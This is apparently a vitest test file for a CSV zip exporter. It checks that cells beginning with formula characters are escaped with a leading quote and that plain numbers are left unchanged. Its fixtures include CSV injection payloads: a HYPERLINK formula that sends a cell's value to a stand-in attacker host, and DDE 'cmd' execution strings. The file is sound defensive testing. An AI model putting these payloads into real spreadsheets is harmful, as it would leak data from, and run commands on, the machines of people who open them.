import { mkdtemp, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { describe as d, f } from '../test/fixtures/global.js';
import { readCsvZipTable } from '../test/read-output.js';
import { CsvZipWriter, escapeFormula } from './csv-zip.js';

describe('CSV formula escaping', () => {
  it('prefixes cells that a spreadsheet would run as formulas', () => {
    for (const v of ['=1+1', '=HYPERLINK("https://evil.example.com?"&A1)', '+cmd|"/c calc"!A0', '-2+3+cmd|x', '@SUM(A1)', '\t=1', '\r=1', '-', '+61 400 000 000']) {
      expect(escapeFormula(v)).toBe(`'${v}`);
    }
  });

  it('leaves plain numbers, dates, other text and nulls alone', () => {
    for (const v of ['-5', '+1', '-1234.50', '1e5', '-2E-3', '0.25', '2024-01-02T03:04:05.000Z', 'Acme = best', "'quoted", '']) {
      expect(escapeFormula(v)).toBe(v);
    }
    expect(escapeFormula(null)).toBeNull();
  });

  describe('in the zip', () => {
    let outDir: string;
    beforeEach(async () => {
      outDir = await mkdtemp(path.join(tmpdir(), 'sfx-csv-'));
    });
    afterEach(async () => {
      await rm(outDir, { recursive: true, force: true });
    });

    it('escapes object and meta tables, and keeps numbers intact', async () => {
      const w = new CsvZipWriter({ outDir, baseName: 'x', workDir: path.join(outDir, '.sf-exfil'), columnMode: 'text' });
      await w.open();
      const schema = { object: 'Lead', fields: d('Lead', [f('Id', 'id'), f('Company'), f('AnnualRevenue', 'currency')]).fields };
      const sink = await w.beginObject(schema);
      await sink.writePage({
        columns: ['Id', 'Company', 'AnnualRevenue'],
        rows: [
          ['00Q000000000000001', '=HYPERLINK("https://evil.example.com")', '-1500.25'],
          ['00Q000000000000002', 'Acme', '42'],
        ],
      });
      await sink.commit();
      await w.writeMetaTable('_files', ['id', 'title'], [['069000000000000001', '@SUM(1)']]);
      const [zip] = await w.close({ manifest: {}, run: { runId: 'r', startedAt: '', finishedAt: '', status: 'complete', orgId: '00D000000000000AAA', username: 'user@example.com', toolVersion: '0', objects: 1, rows: 2 } });

      const lead = await readCsvZipTable(zip as string, 'Lead');
      expect(lead.rows.map((r) => r['Company'])).toEqual([`'=HYPERLINK("https://evil.example.com")`, 'Acme']);
      expect(lead.rows.map((r) => r['AnnualRevenue'])).toEqual(['-1500.25', '42']);
      expect((await readCsvZipTable(zip as string, '_files')).rows[0]?.['title']).toBe("'@SUM(1)");
    });
  });
});
